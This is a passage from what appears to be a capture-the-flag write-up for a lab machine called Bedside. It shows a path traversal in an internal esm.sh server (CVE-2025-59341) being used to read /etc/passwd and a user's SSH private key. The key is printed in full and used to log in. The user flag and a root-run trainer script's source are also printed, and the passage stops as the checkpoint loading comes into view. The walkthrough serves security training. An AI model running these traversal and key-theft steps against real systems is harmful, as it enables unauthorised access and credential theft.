./staging/95fdfa9b-ba18-4656-b0b1-dd34a47e8cff.txt
./staging/898118a7-5a65-431e-a4d5-c415e40adff1.txt
./staging/8998ac72-d426-4ed2-9995-ea36e0ff622f.txt
./staging/c5e981e5-b352-4851-8ffd-5d04ae80f833.txt
./staging/beee721b-4b6e-4a20-8680-bf1c5bcf60dc.txt
./staging/925629cd-c6bd-480d-9949-9acd46af9c70.txt
./staging/cb66d99f-7a75-42ea-b624-48008817b55c.txt
./staging/ba4ae1b4-346d-4d92-adb1-f8560388425a.txt
./staging/01d13639-040e-49f3-a6db-828feea8a4cc.txt
./staging/5818fa57-5634-4281-801b-8fa29d6d764d.txt
./staging/bab9521c-98b2-4016-b338-a71cbac6e6e3.txt
./staging/37068407-c044-4bde-a0e6-071bbd882c55.txt
./staging/22ee96be-9156-469d-82c6-96968352e5d3.txt
./staging/937cc676-f00f-4ad8-8ef1-2c5e5173a203.txt
./staging/fcb62d32-f0c3-420f-8468-360f557d8e8a.txt
./staging/11e62f20-6992-4bbb-90fd-9dee10c2cf35.txt
./staging/fb3a0322-c0fc-43b8-b172-cae932d7104c.txt
./staging/bdc50dcb-2efa-489e-b7d7-503d59588c08.txt
./staging/ae22b54c-5c2e-4297-b0ae-f380d95dff28.txt
./staging/05461ddf-583f-4886-a98d-5448d05a32bb.txt
./staging/4a5020a8-3285-4aa0-8516-b53347e9a0b6.txt
./staging/a67cf53e-0a62-493e-82b3-679e2953c09c.txt
./staging/eb97d980-499f-4889-b9ce-19e2627ac4dd.txt
./staging/c341c6cc-6c35-42ba-b7af-e974ac51bd4b.txt
./staging/27c97747-a43d-4679-97cd-62abc5dd4157.txt
./staging/e5ce0233-10ad-463d-baef-9588d38d4fb9.txt
./staging/374abab4-eed5-4c60-b760-9fb7e0dc3645.txt
./staging/a6f4d518-dc7c-4fdd-aa99-5c466f936b2c.txt
./staging/fa6ea278-0f83-4680-a865-beed93348f1c.txt
./staging/53754370-cf11-4ab6-9ded-8f84705ec2bb.txt
./staging/0de3a725-b6fc-4561-9168-31eef72f6124.txt
./staging/ff403515-bb17-48fd-bdf1-1f1d89c3af8b.txt
./staging/4af0ef7c-cb5e-4e3a-91df-b9964b7ded2b.txt
./staging/54cda5c4-f9f4-4d5f-913b-85100ef5fc48.txt
./staging/57ab44f7-8f21-4f65-a39d-7bca16abb355.txt
./staging/c3df1631-c08a-4388-a692-398952faafcf.txt
./staging/024b80e5-a3a7-4e50-be9e-2d035ebfbb05.txt
./staging/aaa79558-565e-4fa3-b3b2-5cb7e455dd16.txt
./staging/94ee5198-482e-4c8d-868e-d467354bc26d.txt
./staging/ae0abaa8-cb90-42b3-9343-04f17d4592fe.txt
./staging/0129587e-8fdc-4bb5-996d-6257c826d6fb.txt
./staging/0ce0d4d7-2de5-4d5c-abbb-99c810a6d336.txt
./staging/6f512398-fc23-4e86-9111-c1753a5711e4.txt
./staging/c1bc5337-fc60-4da9-b800-3ef9c65289c3.txt
./staging/7838b9d0-1569-4838-bb1c-8119dbbc6ba7.txt
./staging/980bfc62-e9af-457f-b03b-db16567a2dcb.txt
./staging/e452c9a4-886d-4270-bd05-1f60e6746df5.txt
./staging/336d2131-1945-45db-8d3c-297320fb4ece.txt
./staging/f2dbfc53-c047-41c1-b5c5-77dd788aaa25.txt
./staging/0c5ca9ed-675c-4207-ace7-c07c9586f53b.txt
./staging/4591838f-6d65-43e1-8419-21e9ef5a6770.txt
./staging/306acbf7-7521-4c84-b135-f8caca22bced.txt
./staging/1f7c32ae-ebf9-4116-bbf0-c992557f1e22.txt
./staging/b8465d68-7f4c-4da8-8524-233bf9518c9a.txt
./staging/e4dc188c-abc4-4a3a-89e0-395c21d5b1fb.txt
./staging/ae28cbdd-f988-44ea-a8ff-e719afb047ad.txt
./staging/c5e30b47-f646-40f2-81d2-f6ab07c10d3e.txt
./staging/6459543e-8762-4e12-a530-8ad06789687e.txt
./staging/3b028656-d797-42bf-bcc3-a0dce6962853.txt
./staging/67ba343f-464f-4794-b00c-a3c150cb1659.txt
./staging/a5b96227-abec-46eb-ad6c-8ffa3a728ef5.txt
./staging/226509d3-36ee-496a-b4b7-ae3b06cb6b61.txt
./staging/932d9121-1fdd-4272-934f-f9744e3f880f.txt
./staging/b5a048a0-1cb7-4b40-be39-22e5bb59f8c6.txt
./staging/83f8e6b3-481d-4d13-a226-60e67a065b9c.txt
./staging/5b980d43-8d75-4623-9f3f-3c448dc7b41b.txt
./staging/7f16656f-ea6f-475c-8f6c-a016eb0cd5ab.txt
./staging/30cfc5d3-a930-4907-a2d8-dad8d86c3807.txt
./staging/be51ed08-322a-4e98-b71c-494afb188bee.txt
./staging/95914f85-0678-4fdb-b813-1b03c6bd3ebf.txt
./staging/f13277c5-525a-460e-8a00-a6c1420faf0b.txt
./staging/1fc983a7-52b0-4693-87de-49655748253e.txt
./staging/efd70b5d-9483-49c7-8d28-ca657c05d59d.txt
./staging/0fbeaf5f-a832-4c37-953e-21538b84bcdf.txt
./staging/8fc6218e-354f-44a2-a27a-b961206d6264.txt
./staging/e9401524-6743-4228-8ed7-926713bd616a.txt
./staging/ca5c4bad-b696-4d97-a697-dde484f7e41c.txt
./staging/7fbb68dc-6da1-4fc3-8cba-5313d89807fe.txt
./staging/0be30f39-171d-431f-9da5-e93aa337d7af.txt
./staging/a12a506d-9a46-403f-b6f8-f784ad52a22c.txt
./staging/176570f3-3964-44f9-a4e8-a8357cd50a4c.txt
./staging/2ef98d78-9888-4e5a-81d3-aea57ad0bad6.txt
./staging/8fbb7a1b-45f6-4dbe-8228-7402d2a5caea.txt
./staging/300c028d-26af-49ae-9faa-617df280bfb0.txt
./staging/558d8236-c200-43dc-89f2-dc91bace16cb.txt
./staging/d1b1acde-2df6-4e3f-805d-14028765dad3.txt
./staging/e90e5cee-61fa-4ce9-a1eb-e92718bf5eae.txt
./staging/d7119166-d288-4567-a723-2988c22342f0.txt
./staging/27c9b4ee-2111-460c-b422-a45b39dde959.txt
./staging/3135c391-a21f-4634-bf99-5779991e87c3.txt
./staging/52ec6958-4316-4e9e-8bb2-6b4bdf790f67.txt
./staging/e62ea21b-dc46-4931-ac33-ebaef6087464.txt
./staging/287e07b1-ea5a-4e23-ba2e-34cda2eef19e.txt
./staging/0c728f5f-ae67-4817-91d3-ef7e2c91bd3c.txt
./staging/bd773198-9058-4f10-836b-210cd90f0f20.txt
./staging/e2ea53dc-915c-492f-8a6f-32bf717f6b5c.txt
./staging/8d6a408c-47e9-4402-bb49-db8a892b2ae4.txt
./staging/b23296c2-0f74-4cce-80ee-ee80e531342a.txt
./staging/9618e37f-78c2-4d10-9711-fc7560f7b60d.txt
./staging/04f1f199-1825-49ab-9cef-69339cdf6734.txt
./staging/f64d33aa-c887-447d-b177-7a0fc384edc5.txt
./staging/6bbda4a0-110a-4d13-8b37-482721f47790.txt
./staging/8a2d86b7-a4df-4941-9ca5-361e0b9f95a8.txt
./staging/9e2087d6-b7c5-41d3-a823-71122aabaaa7.txt
./staging/0c6420e7-a716-433f-adf4-ebdac55daf6c.txt
./staging/f01c9452-cdb4-48c7-b237-6fa408009b06.txt
./staging/87d4ac48-b165-40d9-b275-820f59f349f1.txt
./staging/586546c2-922a-481e-9253-dd50715efdc8.txt
./staging/5c30ffc7-6460-4fec-ac33-dd71647e8589.txt
./staging/f4b45cf9-9d6c-4951-9fa6-84d718170138.txt
./staging/f69f6f81-7aa9-40e2-877d-df8a1f2ef6dc.txt
./staging/b643f0c4-83fa-4cfd-ba65-841b8df6628a.txt
./staging/236db04d-ea50-4013-b02d-1ae9c3ead0f1.txt
./staging/cfe5d9c3-f220-48da-a0ae-75672c179e13.txt
./staging/667e0f5b-dd2b-4767-af26-def47ec0a742.txt
./staging/fbc0afd9-6b19-48f4-a09c-f9d788d29b83.txt
./staging/4f0f6381-1df7-4cfd-9e37-9e8489b8d2db.txt
./staging/fc56b858-4e9f-41a2-9219-9fd2707d97ae.txt
./staging/73f9d830-5e55-4a30-917c-168c26e7aa60.txt
./staging/6a24e6df-3b9a-47c4-885a-2e35f473a5ff.txt
./staging/4ca2334b-a0ce-4743-a2fd-20c71e4213bc.txt
./staging/0c0a91c4-03e2-4e4f-8cd1-aa2830a509ac.txt
./staging/5d70ec60-de2b-46d7-aecb-a4b168c1af3f.txt
./staging/4da7c4c6-729d-4efb-a3e7-d558b39c5022.txt
./staging/8ae5b739-da82-4078-8b48-0ab509e3959c.txt
./staging/2af98018-8541-4e01-894c-576c4b97f33b.txt
./staging/b70dfaf9-3118-4800-9e49-6e066e74606b.txt
./staging/5fb5e25d-4366-4097-b85a-24866ed649f0.txt
./staging/872f37c2-4cfd-4eff-b749-ed698a06f24a.txt
./staging/e261c1a0-f720-4317-9b4f-70da3351c9dc.txt
./staging/f93594fb-03bd-44dd-a7b8-4a61f99d211e.txt
./staging/71d9cbc7-2aad-484b-8aae-b5858ecdd377.txt
./staging/a5c7fdda-01d4-44e8-be5f-389778c703a6.txt
./staging/beabd23b-0924-4cdf-87e3-0a100efacdf7.txt
./staging/5b86d393-e41b-4571-bf8e-5fa8ca49b636.txt
./staging/72dee41a-5c89-43e8-9158-26709e0c8383.txt
./staging/0dc542a7-4f6d-4564-9361-961043e8c219.txt
./staging/55fd54d4-93cb-4363-8349-dbe5d26a75d9.txt
./staging/089384bb-dd18-4290-8424-923adbab5160.txt
./staging/05b68e30-42ad-496b-b2cc-4637b1b8a0f4.txt
./staging/2fd08955-5b6b-4600-852c-ed68fb7db71f.txt
./staging/c07c899a-f42f-49fe-a919-fa79a47ea59a.txt
./staging/be061641-b755-41d3-82e7-3d6df283202b.txt
./staging/4a0812ee-70b4-4fef-9b85-6802e13d05c8.txt
./staging/02c02861-040d-4b37-b8d2-d117f3eea7a5.txt
./staging/9664a709-5feb-4f97-90b0-42d0b87c33ca.txt
./staging/1e4fe0bf-bb58-481d-b65a-59896a8f00e8.txt
./staging/e8330816-3fbc-4071-97b2-c28544fb4ea6.txt
./staging/69b03882-7f98-496a-a090-c5cee7a530da.txt
./staging/80051535-a49f-4988-bcbe-6bfec7f235c8.txt
./staging/4462d0f6-2fd3-48d0-b17c-5371a820a0ea.txt
./staging/cbbc64ce-c6af-43a5-99d5-0fa16a1779d3.txt
./staging/c37234af-7dd3-4077-b634-1e6916cb3440.txt
./staging/1df7c859-a4ba-4bf6-90da-35cb150dc2f6.txt
./staging/89d6af8d-2d54-46c3-90a3-be561b041f58.txt
./staging/20074d7f-e657-47c5-a09f-fddd27801fa5.txt
./staging/14e58508-d373-420a-8be9-8cff7edb0038.txt
./staging/4bfd2e0f-0cb8-46d2-96b0-214d912c364d.txt
./staging/29146b15-a558-41fc-b096-e163e62cb74c.txt
./staging/2ba06ff2-cb9d-446d-9a1c-8b5ef8f5df3a.txt
./staging/2a4776b2-63c1-4e05-b601-a696f9990bad.txt
./staging/a739ac1a-5f95-4eec-b7dc-c92b6cb31b89.txt
./staging/2bcd949e-7988-462f-a2ae-7ff38aa23936.txt
./staging/8726172d-1af8-4f23-8285-ab1cbc9d9795.txt
./staging/46883d87-ffa8-4d09-ae27-79ac50c45de5.txt
./checkpoints
./models
```

### Internal esm.sh Development Server

The filtered external `3000/TCP` service was reachable from inside the container. The response showed a React-based image viewer and development tooling from `esm.sh`.

```shell
datawrangler@data-wrangler:/app$ curl 127.0.0.1:3000
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <title>Bedside Clinic - Image Viewer</title>
  <style>
    body {
      font-family: 'Segoe UI', sans-serif;
      background-color: #f4f9fc;
      color: #0b3d91;
      margin: 0;
      padding: 20px;
    }

    h1 {
      text-align: center;
      color: #0b3d91;
    }

    #root {
      display: flex;
      flex-direction: column;
      align-items: center;
    }

    .viewer {
      display: flex;
      flex-direction: column;
      align-items: center;
      margin-top: 20px;
    }

    .mask-grid {
      display: grid;
      grid-template-columns: repeat(5, 40px);
      gap: 2px;
      margin-top: 10px;
    }

    .cell {
      width: 40px;
      height: 40px;
      display: flex;
      justify-content: center;
      align-items: center;
      font-weight: bold;
      border-radius: 4px;
      color: #ffffff;
    }

    .cell-0 { background-color: #a0c4ff; }
    .cell-1 { background-color: #0077b6; }

    .controls {
      margin-top: 15px;
      display: flex;
      gap: 10px;
      align-items: center;
    }

    .controls button {
      padding: 6px 12px;
      font-size: 14px;
      border-radius: 4px;
      border: none;
      background-color: #0b3d91;
      color: white;
      cursor: pointer;
    }

    .controls button:disabled {
      background-color: #a0c4ff;
      cursor: not-allowed;
    }
  </style>
</head>
<body>
  <h1>Bedside Clinic - Image Viewer</h1>
  <div id="root"></div>

  <script type="module">
        import React from './vendor/react.js';
        import ReactDOM from './vendor/react-dom.js';
        import _ from './vendor/lodash.js';

    // Simulate fetching multi-slice MRI + mask data
    async function fetchSlices() {
      // For demo: generate 5 slices with random masks
      const slices = [];
      for (let i = 0; i < 5; i++) {
        const mask = Array.from({ length: 5 }, () =>
          Array.from({ length: 5 }, () => Math.round(Math.random()))
        );
        slices.push({ id: `slice_${i+1}`, mask });
      }
      return slices;
    }

    function MaskGrid({ mask }) {
      return (
        <div className="mask-grid">
          {mask.flat().map((cell, idx) => (
            <div key={idx} className={`cell cell-${cell}`}>{cell}</div>
          ))}
        </div>
      );
    }

    function Viewer({ slices }) {
      const [currentIndex, setCurrentIndex] = React.useState(0);
      const slice = slices[currentIndex];

      const prevSlice = () => setCurrentIndex(idx => Math.max(0, idx - 1));
      const nextSlice = () => setCurrentIndex(idx => Math.min(slices.length - 1, idx + 1));

      return (
        <div className="viewer">
          <h2>{slice.id}</h2>
          <MaskGrid mask={slice.mask} />
          <div className="controls">
            <button onClick={prevSlice} disabled={currentIndex === 0}>Previous Slice</button>
            <span>Slice {currentIndex + 1} / {slices.length}</span>
            <button onClick={nextSlice} disabled={currentIndex === slices.length - 1}>Next Slice</button>
          </div>
        </div>
      );
    }

    function App() {
      const [slices, setSlices] = React.useState([]);

      React.useEffect(() => {
        fetchSlices().then(setSlices);
      }, []);

      return slices.length > 0 ? <Viewer slices={slices} /> : <p>Loading slices...</p>;
    }

    ReactDOM.render(<App />, document.getElementById('root'));
  </script>
</body>
</html>
<script type="module">import createHotContext from"/@hmr";const hot=createHotContext("/index.html");hot.watch(()=>location.reload());</script><script>console.log("%c💚 Built with esm.sh/x, please uncheck \"Disable cache\" in Network tab for better DX!", "color:green")</script>
```

## Privilege Escalation to developer

### CVE-2025-59341: esm.sh Local File Inclusion (LFI)

The internal `esm.sh` development server was vulnerable to path traversal, allowing arbitrary local files to be read through HTTP requests. The `--path-as-is` option was required so that `curl` did not normalize the `../` segments before sending the request.

```shell
datawrangler@data-wrangler:/app$ curl --path-as-is 127.0.0.1:3000/../../../../../etc/passwd
```

```shell
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
systemd-timesync:x:991:991:systemd Time Synchronization:/:/usr/sbin/nologin
messagebus:x:990:990:System Message Bus:/nonexistent:/usr/sbin/nologin
sshd:x:989:65534:sshd user:/run/sshd:/usr/sbin/nologin
developer:x:1000:1000:developer,,,:/home/developer:/bin/bash
datawrangler:x:988:1001::/home/datawrangler:/bin/sh
_laurel:x:987:987::/var/log/laurel:/bin/false
polkitd:x:986:986:User for polkitd:/:/usr/sbin/nologin
```

| Username  |
| --------- |
| developer |

### Leaking the developer SSH Private Key

After confirming arbitrary file read with `/etc/passwd`, the next target was the developer user's SSH material. Reading `/home/developer/.ssh/id_rsa` through the same `Local File Inclusion` (`LFI`) primitive disclosed the private key.

```shell
curl --path-as-is 127.0.0.1:3000/../../../../../home/developer/.ssh/id_rsa
```

```shell
-----BEGIN OPENSSH PRIVATE KEY-----rl --path-as-is 127.0.0.1:3000/../../../../../home/developer/.ssh/id_rsa
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACAif7DtVQ9X236vlEhd0VzSJ0ZJVzyrwAb7zT5IOZotAAAAAJj05ixK9OYs
SgAAAAtzc2gtZWQyNTUxOQAAACAif7DtVQ9X236vlEhd0VzSJ0ZJVzyrwAb7zT5IOZotAA
AAAEBySF+9afvOfxLBTbYWcyNm7zOrsXrKdvfkg/vvFZaiwiJ/sO1VD1fbfq+USF3RXNIn
RklXPKvABvvNPkg5mi0AAAAAEWRldmVsb3BlckBiZWRzaWRlAQIDBA==
-----END OPENSSH PRIVATE KEY-----
```

### SSH Access as developer

The leaked private key was saved locally, permissions were restricted to satisfy SSH client requirements, and the key was used to authenticate as `developer` on the host.

```shell
┌──(kali㉿kali)-[/mnt/…/HTB/Machines/Bedside/files]
└─$ cat developer.id_rsa      
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACAif7DtVQ9X236vlEhd0VzSJ0ZJVzyrwAb7zT5IOZotAAAAAJj05ixK9OYs
SgAAAAtzc2gtZWQyNTUxOQAAACAif7DtVQ9X236vlEhd0VzSJ0ZJVzyrwAb7zT5IOZotAA
AAAEBySF+9afvOfxLBTbYWcyNm7zOrsXrKdvfkg/vvFZaiwiJ/sO1VD1fbfq+USF3RXNIn
RklXPKvABvvNPkg5mi0AAAAAEWRldmVsb3BlckBiZWRzaWRlAQIDBA==
-----END OPENSSH PRIVATE KEY-----
```

```shell
┌──(kali㉿kali)-[/mnt/…/HTB/Machines/Bedside/files]
└─$ chmod 600 developer.id_rsa
```

```shell
┌──(kali㉿kali)-[/mnt/…/HTB/Machines/Bedside/files]
└─$ ssh -i developer.id_rsa developer@bedside.htb
The authenticity of host 'bedside.htb (10.129.248.191)' can't be established.
ED25519 key fingerprint is: SHA256:6KXNtM+ZBlC8VxTPpjym9E57sk/MAGEgLJ86fr/fhY8
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added 'bedside.htb' (ED25519) to the list of known hosts.
================================================================================
|                                                                              |
|                         BEDSIDE CLINIC NETWORK                               | 
|                                                                              |
|          Authorized Access Only. All activities are monitored.               |
|                                                                              |
|  NOTICE TO SYSTEM ADMINISTRATORS:                                            |
|  - Maintain patient data confidentiality and HIPAA compliance.               |
|  - Always check the Change Management schedule before escalating.            |
|  - Follow IT security policies for updates, backups, and monitoring.         |
|                                                                              |
|  SYSTEM OPERATIONS TEAM                                                      |
|  Bedside Clinic - Clinical IT Department                                     |
|                                                                              |
================================================================================

Linux bedside 6.12.95+deb13-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.12.95-1 (2026-07-04) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
developer@bedside:~$
```

## user.txt

With SSH access as `developer`, the user flag could be read from the home directory.

```shell
developer@bedside:~$ cat user.txt 
9feddcf831fcbaca2de746154011e0f6
```

## Enumeration (developer)

The `developer` account provided a normal host shell, so enumeration shifted from the container to the underlying machine.

```shell
developer@bedside:~$ id
uid=1000(developer) gid=1000(developer) groups=1000(developer),100(users)
```

### Sudo Privileges

The sudo rules showed that `developer` could run the Bedside trainer as `root` without a password. This immediately made `/opt/trainer/bedside_trainer.py` the primary target for source code review.

```shell
developer@bedside:~$ sudo -l
Matching Defaults entries for developer on bedside:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User developer may run the following commands on bedside:
    (ALL) NOPASSWD: /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

### Trainer Source Code Analysis

The trainer script used `/datastore` for all operational data. This was significant because `/datastore` had already been observed from the `datawrangler` container and was writable by the `dataops` group. A root-executed host-side training process consuming files from a container-writable datastore created a trust boundary issue.

```shell
developer@bedside:~$ cat /opt/trainer/bedside_trainer.py
#!/usr/bin/env python3
"""
Bedside Clinic - MONAI trainer (v0.1.0-beta)

This software is an internal beta release intended for use by company staff and developers
for testing, experimentation, and development purposes only.

Key points:

- Staff must **exercise caution** and ensure proper backups of any data used with this tool.
- This tool should **not be used for clinical decision-making** or in patient care.
- Further development, testing, and validation are required before any production deployment.

Usage:
    python bedside_trainer.py [--epochs N] [--batch-size N] [--lr LR] [--scanner /dev/usbscanner0]

Notes:
- Root access is required if specifying a hardware scanner.
- RAW_DIR is currently a placeholder for future integration. Preprocessing features will be added in the future to handle more complex files (DICOM, NIfTI, etc.)
- Current data flow is as follows: [staging/] > [processed/] > (DataLoader) > model
- Script is currently fully functional with image files (jpeg, png, etc.). Refer to allowed extensions for supported types. 

"""

import os
import sys
import shutil
import argparse
from pathlib import Path
from datetime import datetime
import logging
import warnings
import torch
import torch.nn as nn
import torch.optim as optim
from torch.utils.tensorboard import SummaryWriter
from torch.utils.data import DataLoader

# MONAI imports
warnings.filterwarnings("ignore", category=FutureWarning)
from monai.data import Dataset, CacheDataset
from monai.transforms import (
    Compose, LoadImaged, EnsureChannelFirstd, ScaleIntensityd,
    RandSpatialCropd, ToTensord, EnsureTyped, ResizeWithPadOrCropd
)
from monai.handlers import CheckpointLoader  # <-- Correct import

# --------------------------
# Datastore paths
# --------------------------
DATASTORE_ROOT = Path("/datastore")
CHECKPOINT_DIR = DATASTORE_ROOT / "checkpoints"
LOGS_DIR = DATASTORE_ROOT / "logs"
MODELS_DIR = DATASTORE_ROOT / "models"
PROCESSED_DIR = DATASTORE_ROOT / "processed"
RAW_DIR = DATASTORE_ROOT / "raw"
STAGING_DIR = DATASTORE_ROOT / "staging"

for d in (CHECKPOINT_DIR, LOGS_DIR, MODELS_DIR, PROCESSED_DIR, RAW_DIR, STAGING_DIR):
    d.mkdir(parents=True, exist_ok=True)

# --------------------------
# Logging setup
# --------------------------
log_file = LOGS_DIR / f"training_{datetime.now().strftime('%Y%m%d-%H%M%S')}.log"
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(message)s",
    handlers=[
        logging.FileHandler(log_file),
        logging.StreamHandler(sys.stdout)
    ]
)
logger = logging.getLogger(__name__)

# --------------------------
# File types
# --------------------------
ALLOWED_EXTS = {
    "jpeg", "jpg", "png", "bmp", "tiff", "tif",
    "gif", "dcm", "ima", "mhd", "raw", "nrrd",
    "nii", "gz", "hdr", "img", "zip", "tar", "tar.gz", "7z",
    "pdf", "txt", "npy"
}

# --------------------------
# Device
# --------------------------
DEVICE = torch.device("cuda" if torch.cuda.is_available() else "cpu")

# --------------------------
# Utility functions
# --------------------------
def find_latest_checkpoint(checkpoint_dir: Path):
    ckpts = sorted(checkpoint_dir.glob("*.pt"), key=os.path.getmtime)
    return ckpts[-1] if ckpts else None

def is_nifti(p: Path):
    return p.suffix in (".nii", ".gz") and (p.name.endswith(".nii") or p.name.endswith(".nii.gz"))

def collect_processed_files(processed_dir: Path, limit=None):
    files = [p for p in processed_dir.glob("**/*") if p.is_file() and p.suffix.lower().lstrip(".") in ALLOWED_EXTS]
    if limit:
        files = files[:limit]
    return [{"image": str(p)} for p in files]

def conservative_promote_from_staging(staging_dir: Path, processed_dir: Path, max_files=100):
    promoted = 0
    for p in sorted(staging_dir.iterdir()):
        if promoted >= max_files:
            break
        if not p.is_file():
            continue
        ext = p.suffix.lower().lstrip(".")
        if ext in ALLOWED_EXTS:
            dest = processed_dir / p.name
            try:
                shutil.move(str(p), str(dest))
                promoted += 1
            except Exception as e:
                logger.warning(f"Failed to promote {p}: {e}")
    return promoted

def prepare_dataloader_from_processed(processed_dir: Path, batch_size: int):
    data = collect_processed_files(processed_dir)
    if not data:
        return None, 0

    contains_nifti = any(is_nifti(Path(d["image"])) for d in data)

    if contains_nifti:
        transforms = Compose([
            LoadImaged(keys=["image"]),
            EnsureChannelFirstd(keys=["image"]),
            ScaleIntensityd(keys=["image"]),
            RandSpatialCropd(keys=["image"], roi_size=(64,64,64), random_size=False),
            EnsureTyped(keys=["image"])
        ])
        dataset = CacheDataset(data=data, transform=transforms, cache_rate=1.0, num_workers=1)
    else:
        transforms = Compose([
            LoadImaged(keys=["image"]),
            EnsureChannelFirstd(keys=["image"]),
            ScaleIntensityd(keys=["image"]),
            ResizeWithPadOrCropd(keys=["image"], spatial_size=(64,64)),
            ToTensord(keys=["image"]),
            EnsureTyped(keys=["image"])
        ])
        dataset = Dataset(data=data, transform=transforms)

    dataloader = DataLoader(dataset, batch_size=batch_size, shuffle=True, num_workers=1)
    return dataloader, len(data)

def build_model(dataloader=None, hidden_dim=128):
    if dataloader is None:
        raise ValueError("Dataloader must be provided to infer input size.")
    sample_batch = next(iter(dataloader))["image"].to(torch.device("cpu"))
    n_features = sample_batch.numel() // sample_batch.shape[0]
    logger.info(f"Auto-detected input features: {n_features}")
    model = nn.Sequential(
        nn.Flatten(),
        nn.Linear(n_features, hidden_dim),
        nn.ReLU(),
        nn.Linear(hidden_dim, 1)
    )
    return model

# --------------------------
# Main
# --------------------------
def main():
    parser = argparse.ArgumentParser(description="MONAI trainer with datastore integration")
    parser.add_argument("--epochs", "-e", type=int, default=50, help="Number of training epochs")
    parser.add_argument("--batch-size", "-b", type=int, default=4, help="Batch size")
    parser.add_argument("--lr", type=float, default=1e-3, help="Learning rate")
    parser.add_argument("--scanner", type=str, default=None, help="Hardware scanner device (requires root)")
    args = parser.parse_args()

    if args.scanner and os.geteuid() != 0:
        logger.error("Root access required to use a hardware scanner. Exiting.")
        sys.exit(1)

    NUM_EPOCHS = args.epochs
    BATCH_SIZE = args.batch_size
    LEARNING_RATE = args.lr
    SAVE_INTERVAL = 5

    logger.info(f"Device: {DEVICE}")

    dataloader, n_data = prepare_dataloader_from_processed(PROCESSED_DIR, BATCH_SIZE)
    if n_data == 0:
        promoted = conservative_promote_from_staging(STAGING_DIR, PROCESSED_DIR, max_files=200)
        if promoted:
            logger.info(f"Promoted {promoted} files from staging -> processed")
            dataloader, n_data = prepare_dataloader_from_processed(PROCESSED_DIR, BATCH_SIZE)
        else:
            logger.warning("No data available to train. Exiting.")
            return

    logger.info(f"Using {n_data} samples for training.")

    model = build_model(dataloader).to(DEVICE)
    optimizer = optim.Adam(model.parameters(), lr=LEARNING_RATE)
    loss_fn = nn.MSELoss()

    # --------------------------
    # Checkpoint loading (MONAI-compatible callable form)
    # --------------------------
    latest_ckpt = find_latest_checkpoint(CHECKPOINT_DIR)
    start_epoch = 0
    if latest_ckpt:
        logger.info(f"Found checkpoint {latest_ckpt}, loading with CheckpointLoader (callable mode)...")
        loader = CheckpointLoader(
            load_path=str(latest_ckpt),
            load_dict={"model": model, "optimizer": optimizer},
            map_location=DEVICE
        )

        # Minimal mock engine for MONAI handler compatibility
        class MockEngine:
            def __init__(self):
                self.state = type("State", (), {})()
                self.state.max_epochs = None
                self.state.epoch = 0

        engine = MockEngine()
        loader(engine)  # invoke the handler directly

        # Retrieve saved epoch if available
        if hasattr(engine.state, "epoch") and engine.state.epoch:
            start_epoch = engine.state.epoch
        elif hasattr(loader, "loaded_objects") and "epoch" in loader.loaded_objects:
            start_epoch = loader.loaded_objects["epoch"]

        logger.info(f"Resuming from epoch {start_epoch}")

    writer = SummaryWriter(log_dir=str(LOGS_DIR / datetime.now().strftime("%Y%m%d-%H%M%S")))

    # Training loop
    for epoch in range(start_epoch, NUM_EPOCHS):
        model.train()
        epoch_loss = 0.0
        for batch in dataloader:
            imgs = batch["image"].to(DEVICE)
            target = torch.zeros((imgs.shape[0], 1), device=DEVICE)

            optimizer.zero_grad()
            out = model(imgs)
            loss = loss_fn(out, target)
            loss.backward()
            optimizer.step()
            epoch_loss += float(loss.item())

        avg_loss = epoch_loss / max(1, len(dataloader))
        logger.info(f"[EPOCH {epoch+1}/{NUM_EPOCHS}] avg_loss: {avg_loss:.6f}")

        if (epoch + 1) % SAVE_INTERVAL == 0 or (epoch + 1) == NUM_EPOCHS:
            ckpt_payload = {
                "epoch": epoch + 1,
                "model": model.state_dict(),
                "optimizer": optimizer.state_dict()
            }
            ckpt_name = CHECKPOINT_DIR / f"checkpoint_epoch_{epoch+1}.pt"
            torch.save(ckpt_payload, ckpt_name)
            logger.info(f"Saved checkpoint: {ckpt_name}")

    # Save final model
    final_model_file = MODELS_DIR / f"final_model_{datetime.now().strftime('%Y%m%d-%H%M%S')}.pt"
    torch.save({"model": model.state_dict()}, final_model_file)
    logger.info(f"Saved final model: {final_model_file}")
    logger.info("Training completed.")
    writer.close()


if __name__ == "__main__":
    main()
```

The important paths were `DATASTORE_ROOT` and `CHECKPOINT_DIR`. The script looked for model checkpoints under `/datastore/checkpoints`.

```python
